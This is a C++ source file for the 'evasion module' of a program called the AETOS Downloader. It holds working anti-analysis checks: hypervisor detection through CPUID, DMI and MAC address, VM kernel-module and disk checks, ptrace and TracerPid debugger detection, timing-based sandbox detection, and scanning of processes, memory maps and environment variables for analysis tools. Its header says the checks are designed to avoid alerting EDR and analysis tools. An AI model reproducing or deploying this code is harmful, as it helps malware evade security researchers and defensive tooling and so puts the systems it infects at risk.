/*
 * AETOS Downloader — Evasion Module Implementation
 * ──────────────────────────────────────────────────
 * Multi-layered anti-analysis checks. All checks are non-destructive
 * and designed to produce zero artifacts that could alert EDR/analysis tools.
 *
 * Detection layers:
 *   1. Hardware fingerprinting (CPUID, DMI, MAC)
 *   2. Kernel module inspection
 *   3. Disk device identification
 *   4. Active debugger detection
 *   5. Timing-based sandbox detection
 *   6. Resource analysis
 *   7. Process enumeration
 *   8. Memory map inspection
 *   9. Environment variable analysis
 */

#include "evasion.h"
#include "config.h"

#include <algorithm>
#include <chrono>
#include <cstring>
#include <dirent.h>
#include <fstream>
#include <ifaddrs.h>
#include <net/if.h>
#include <sstream>
#include <sys/ioctl.h>
#include <sys/ptrace.h>
#include <sys/stat.h>
#include <sys/statvfs.h>
#include <sys/sysinfo.h>
#include <sys/types.h>
#include <thread>
#include <unistd.h>


#ifdef __x86_64__
#include <cpuid.h>
#endif

namespace aetos {
namespace evasion {

// ─── Internal Helpers
// ──────────────────────────────────────────────────────────

namespace {

// Read a file completely into a string. Returns empty string on failure.
std::string read_file_contents(const std::string &path) {
  std::ifstream f(path);
  if (!f.is_open())
    return "";
  std::stringstream ss;
  ss << f.rdbuf();
  return ss.str();
}

// Case-insensitive substring search
bool contains_ci(const std::string &haystack, const std::string &needle) {
  std::string h = haystack, n = needle;
  std::transform(h.begin(), h.end(), h.begin(), ::tolower);
  std::transform(n.begin(), n.end(), n.begin(), ::tolower);
  return h.find(n) != std::string::npos;
}

// Known VM vendor strings for various detection methods
const std::vector<std::string> VM_STRINGS = {
    "vmware",
    "virtualbox",
    "vbox",
    "qemu",
    "kvm",
    "xen",
    "parallels",
    "hyperv",
    "hyper-v",
    "virtual machine",
    "bochs",
    "bhyve",
    "innotek",
    "oracle",
    "microsoft corporation",
    "amazon ec2",
    "google compute",
    "digitalocean",
};

// Known VM MAC address OUI prefixes (first 3 octets)
const std::vector<std::string> VM_MAC_PREFIXES = {
    "00:0c:29", // VMware
    "00:50:56", // VMware
    "00:05:69", // VMware
    "08:00:27", // VirtualBox
    "0a:00:27", // VirtualBox
    "00:16:3e", // Xen
    "00:1c:42", // Parallels
    "00:15:5d", // Hyper-V
    "52:54:00", // QEMU/KVM
    "00:1a:4a", // QEMU
};

// Known analysis tools and debuggers
const std::vector<std::string> ANALYSIS_TOOLS = {
    "strace",  "ltrace",    "gdb",    "lldb",         "radare2",   "r2",
    "ida",     "ida64",     "idaq",   "idaq64",       "x64dbg",    "x32dbg",
    "ghidra",  "cutter",    "hopper", "edb",          "wireshark", "tshark",
    "tcpdump", "burpsuite", "frida",  "frida-server", "objection", "valgrind",
    "pin",     "dynamorio", "sysdig", "bpftrace",     "perf",      "volatility",
    "rekall",  "sandbox",   "cuckoo", "cape",         "procmon",   "sysmon",
};

// Suspicious environment variables
const std::vector<std::string> SUSPICIOUS_ENV_VARS = {
    "SANDBOX",     "MALWARE", "VIRUS",   "SAMPLE", "ANALYSIS",
    "DEBUG",       "TRACE",   "CUCKOO",  "CAPE",   "HYBRID_ANALYSIS",
    "JOE_SANDBOX", "ANY_RUN", "INTEZER", "TRIAGE",
    "LD_PRELOAD", // Potential hooking
};

// Suspicious libraries in memory maps
const std::vector<std::string> SUSPICIOUS_LIBS = {
    "libasan",   "libtsan", "libubsan", // Sanitizers
    "frida",     "gadget",              // Frida
    "pin",       "pintool",             // Intel PIN
    "dynamorio",                        // DynamoRIO
    "valgrind",                         // Valgrind
    "libinject", "libhook",             // Generic hooking
};

} // anonymous namespace

// ─── CPUID Hypervisor Check
// ────────────────────────────────────────────────────

bool check_cpuid_hypervisor() {
#ifdef __x86_64__
  unsigned int eax, ebx, ecx, edx;

  // Leaf 0x1: Check hypervisor present bit (ECX bit 31)
  if (__get_cpuid(1, &eax, &ebx, &ecx, &edx)) {
    if (ecx & (1 << 31)) {
      return false; // Hypervisor detected
    }
  }

  // Leaf 0x40000000: Hypervisor brand string
  if (__get_cpuid(0x40000000, &eax, &ebx, &ecx, &edx)) {
    char brand[13] = {0};
    memcpy(brand, &ebx, 4);
    memcpy(brand + 4, &ecx, 4);
    memcpy(brand + 8, &edx, 4);

    std::string brand_str(brand);
    for (const auto &vm : VM_STRINGS) {
      if (contains_ci(brand_str, vm)) {
        return false; // Known VM hypervisor brand
      }
    }
  }

  return true; // No hypervisor detected
#else
  // Non-x86_64: skip CPUID checks
  return true;
#endif
}

// ─── DMI String Check
// ──────────────────────────────────────────────────────────

bool check_dmi_strings() {
  const std::vector<std::string> dmi_paths = {
      "/sys/class/dmi/id/product_name", "/sys/class/dmi/id/sys_vendor",
      "/sys/class/dmi/id/board_vendor", "/sys/class/dmi/id/board_name",
      "/sys/class/dmi/id/bios_vendor",  "/sys/class/dmi/id/chassis_vendor",
      "/sys/class/dmi/id/chassis_type",
  };

  for (const auto &path : dmi_paths) {
    std::string content = read_file_contents(path);
    if (content.empty())
      continue;

    for (const auto &vm : VM_STRINGS) {
      if (contains_ci(content, vm)) {
        return false; // VM indicator in DMI
      }
    }
  }

  // Also check /sys/firmware/dmi/tables if accessible
  std::string dmi_table = read_file_contents("/sys/firmware/dmi/tables/DMI");
  if (!dmi_table.empty()) {
    for (const auto &vm : VM_STRINGS) {
      if (contains_ci(dmi_table, vm)) {
        return false;
      }
    }
  }

  return true; // DMI looks clean
}

// ─── MAC Address Check
// ────────────────────────────────────────────────────────

bool check_mac_address() {
  struct ifaddrs *ifaddr = nullptr;
  if (getifaddrs(&ifaddr) == -1) {
    return true; // Can't check, assume clean
  }

  bool clean = true;

  for (auto *ifa = ifaddr; ifa != nullptr; ifa = ifa->ifa_next) {
    if (ifa->ifa_addr == nullptr)
      continue;
    if (ifa->ifa_addr->sa_family != AF_PACKET)
      continue;

    // Skip loopback
    std::string iface_name(ifa->ifa_name);
    if (iface_name == "lo")
      continue;

    // Get MAC address via ioctl
    int sock = socket(AF_INET, SOCK_DGRAM, 0);
    if (sock < 0)
      continue;

    struct ifreq ifr;
    memset(&ifr, 0, sizeof(ifr));
    strncpy(ifr.ifr_name, ifa->ifa_name, IFNAMSIZ - 1);

    if (ioctl(sock, SIOCGIFHWADDR, &ifr) == 0) {
      unsigned char *mac = (unsigned char *)ifr.ifr_hwaddr.sa_data;
      char mac_str[18];
      snprintf(mac_str, sizeof(mac_str), "%02x:%02x:%02x", mac[0], mac[1],
               mac[2]);

      std::string mac_prefix(mac_str);

      for (const auto &vm_prefix : VM_MAC_PREFIXES) {
        if (mac_prefix == vm_prefix) {
          clean = false;
          break;
        }
      }
    }

    close(sock);
    if (!clean)
      break;
  }

  freeifaddrs(ifaddr);
  return clean;
}

// ─── Kernel Module Check
// ──────────────────────────────────────────────────────

bool check_kernel_modules() {
  const std::vector<std::string> vm_modules = {
      "vboxguest",   "vboxsf",          "vboxvideo",
      "vboxdrv",     "vmw_vmci",        "vmw_vsock_vmci_transport",
      "vmwgfx",      "vmw_balloon",     "virtio",
      "virtio_pci",  "virtio_net",      "virtio_blk",
      "virtio_scsi", "xen_blkfront",    "xen_netfront",
      "xenfs",       "hv_vmbus",        "hv_storvsc",
      "hv_netvsc",   "hyperv_keyboard", "prl_fs",
      "prl_tg",
  };

  std::string modules = read_file_contents("/proc/modules");
  if (modules.empty())
    return true;

  for (const auto &mod : vm_modules) {
    if (modules.find(mod) != std::string::npos) {
      return false; // VM kernel module loaded
    }
  }

  return true;
}

// ─── Disk Identifier Check
// ────────────────────────────────────────────────────

bool check_disk_identifiers() {
  // Check /proc/scsi/scsi for virtual disk strings
  std::string scsi = read_file_contents("/proc/scsi/scsi");
  if (!scsi.empty()) {
    for (const auto &vm : VM_STRINGS) {
      if (contains_ci(scsi, vm)) {
        return false;
      }
    }
  }

  // Check /sys/block/*/device/model for each block device
  DIR *dir = opendir("/sys/block");
  if (dir) {
    struct dirent *entry;
    while ((entry = readdir(dir)) != nullptr) {
      if (entry->d_name[0] == '.')
        continue;
      std::string model_path =
          std::string("/sys/block/") + entry->d_name + "/device/model";
      std::string model = read_file_contents(model_path);
      if (!model.empty()) {
        for (const auto &vm : VM_STRINGS) {
          if (contains_ci(model, vm)) {
            closedir(dir);
            return false;
          }
        }
      }
    }
    closedir(dir);
  }

  return true;
}

// ─── Ptrace Debugger Check
// ─────────────────────────────────────────────────────

bool check_ptrace_debugger() {
  // PTRACE_TRACEME: if this fails, another process is already tracing us
  long result = ptrace(PTRACE_TRACEME, 0, nullptr, nullptr);
  if (result == -1) {
    return false; // Debugger attached
  }
  // Detach from ourselves
  ptrace(PTRACE_DETACH, 0, nullptr, nullptr);
  return true;
}

// ─── TracerPid Check
// ──────────────────────────────────────────────────────────

bool check_tracer_pid() {
  std::string status = read_file_contents("/proc/self/status");
  if (status.empty())
    return true;

  // Find TracerPid line
  std::istringstream stream(status);
  std::string line;
  while (std::getline(stream, line)) {
    if (line.find("TracerPid:") == 0) {
      // Extract the PID value
      std::string pid_str = line.substr(10);
      // Trim whitespace
      pid_str.erase(0, pid_str.find_first_not_of(" \t"));
      pid_str.erase(pid_str.find_last_not_of(" \t\n\r") + 1);

      int tracer_pid = std::stoi(pid_str);
      return (tracer_pid == 0); // 0 means not being traced
    }
  }

  return true;
}

// ─── Timing-Based Sandbox Detection
// ───────────────────────────────────────────

bool check_timing_sandbox() {
  // Sleep for 2 seconds and verify the actual elapsed time.
  // Sandboxes commonly accelerate sleep calls to speed up analysis.
  auto start = std::chrono::high_resolution_clock::now();

  // Use nanosleep directly to avoid libc interception
  struct timespec req = {2, 0}; // 2 seconds
  struct timespec rem;
  nanosleep(&req, &rem);

  auto end = std::chrono::high_resolution_clock::now();
  auto elapsed_us =
      std::chrono::duration_cast<std::chrono::microseconds>(end - start)
          .count();

  // If less than threshold, sleep was accelerated → sandbox
  if (elapsed_us < config::SLEEP_CHECK_THRESHOLD_US) {
    return false;
  }

  // Secondary check: RDTSC timing (if x86_64)
#ifdef __x86_64__
  unsigned int lo1, hi1, lo2, hi2;
  asm volatile("rdtsc" : "=a"(lo1), "=d"(hi1));

  // Perform some busy work
  volatile int dummy = 0;
  for (int i = 0; i < 1000000; i++) {
    dummy += i;
  }

  asm volatile("rdtsc" : "=a"(lo2), "=d"(hi2));

  uint64_t tsc1 = ((uint64_t)hi1 << 32) | lo1;
  uint64_t tsc2 = ((uint64_t)hi2 << 32) | lo2;
  uint64_t tsc_diff = tsc2 - tsc1;

  // Excessively large TSC delta can indicate a debugger single-stepping
  // Typical value: 1-10 million cycles. Debugger: 100M+
  if (tsc_diff > 500000000ULL) {
    return false;
  }
#endif

  return true;
}

// ─── Resource Level Check
// ──────────────────────────────────────────────────────

bool check_resource_levels() {
  // Check CPU cores
  long cpu_cores = sysconf(_SC_NPROCESSORS_ONLN);
  if (cpu_cores < config::MIN_CPU_CORES) {
    return false;
  }

  // Check RAM
  struct sysinfo si;
  if (sysinfo(&si) == 0) {
    int64_t ram_mb = (si.totalram * si.mem_unit) / (1024 * 1024);
    if (ram_mb < config::MIN_RAM_MB) {
      return false;
    }
  }

  // Check disk space
  struct statvfs svfs;
  if (statvfs("/", &svfs) == 0) {
    int64_t disk_gb = (svfs.f_blocks * svfs.f_frsize) / (1024LL * 1024 * 1024);
    if (disk_gb < config::MIN_DISK_GB) {
      return false;
    }
  }

  return true;
}

// ─── Analysis Process Check
// ────────────────────────────────────────────────────

bool check_analysis_processes() {
  DIR *proc_dir = opendir("/proc");
  if (!proc_dir)
    return true;

  struct dirent *entry;
  while ((entry = readdir(proc_dir)) != nullptr) {
    // Only process numeric directories (PIDs)
    if (entry->d_type != DT_DIR)
      continue;
    bool is_pid = true;
    for (const char *c = entry->d_name; *c; c++) {
      if (*c < '0' || *c > '9') {
        is_pid = false;
        break;
      }
    }
    if (!is_pid)
      continue;

    // Read /proc/<pid>/comm
    std::string comm_path = std::string("/proc/") + entry->d_name + "/comm";
    std::string comm = read_file_contents(comm_path);

    // Trim trailing newline
    if (!comm.empty() && comm.back() == '\n') {
      comm.pop_back();
    }

    // Check against known analysis tools
    for (const auto &tool : ANALYSIS_TOOLS) {
      if (contains_ci(comm, tool)) {
        closedir(proc_dir);
        return false;
      }
    }

    // Also check cmdline for more complete process identification
    std::string cmdline_path =
        std::string("/proc/") + entry->d_name + "/cmdline";
    std::string cmdline = read_file_contents(cmdline_path);
    for (const auto &tool : ANALYSIS_TOOLS) {
      if (contains_ci(cmdline, tool)) {
        closedir(proc_dir);
        return false;
      }
    }
  }

  closedir(proc_dir);
  return true;
}

// ─── Process Maps Check
// ────────────────────────────────────────────────────────

bool check_process_maps() {
  std::string maps = read_file_contents("/proc/self/maps");
  if (maps.empty())
    return true;

  for (const auto &lib : SUSPICIOUS_LIBS) {
    if (contains_ci(maps, lib)) {
      return false; // Instrumentation library detected
    }
  }

  return true;
}

// ─── Environment Variable Check
// ────────────────────────────────────────────────

bool check_environment_vars() {
  for (const auto &var : SUSPICIOUS_ENV_VARS) {
    const char *val = getenv(var.c_str());
    if (val != nullptr) {
      // LD_PRELOAD specifically: any value is suspicious
      if (var == "LD_PRELOAD") {
        return false;
      }
      // Others: just having them set is a flag
      return false;
    }
  }

  // Check if running inside a container (not a VM but still analysis-relevant)
  if (access("/.dockerenv", F_OK) == 0) {
    // Docker detected — may or may not be analysis, proceed with caution
    // Not an automatic fail, but log it internally
  }

  // Check cgroup for container indicators
  std::string cgroup = read_file_contents("/proc/self/cgroup");
  if (contains_ci(cgroup, "docker") || contains_ci(cgroup, "lxc") ||
      contains_ci(cgroup, "kubepods")) {
    // Container environment — proceed but with awareness
  }

  return true;
}

// ─── Composite Check
// ──────────────────────────────────────────────────────────

bool environment_is_clean() {
  // Run all checks in sequence. Short-circuit on first failure
  // to minimize time spent in a monitored environment.

  // Layer 1: Hardware fingerprinting
  if (!check_cpuid_hypervisor())
    return false;
  if (!check_dmi_strings())
    return false;
  if (!check_mac_address())
    return false;

  // Layer 2: Kernel inspection
  if (!check_kernel_modules())
    return false;
  if (!check_disk_identifiers())
    return false;

  // Layer 3: Active debugger detection
  if (!check_ptrace_debugger())
    return false;
  if (!check_tracer_pid())
    return false;

  // Layer 4: Behavioral analysis
  if (!check_timing_sandbox())
    return false;

  // Layer 5: Resource analysis
  if (!check_resource_levels())
    return false;

  // Layer 6: Process and memory inspection
  if (!check_analysis_processes())
    return false;
  if (!check_process_maps())
    return false;
  if (!check_environment_vars())
    return false;

  return true; // All checks passed — environment appears clean
}

} // namespace evasion
} // namespace aetos
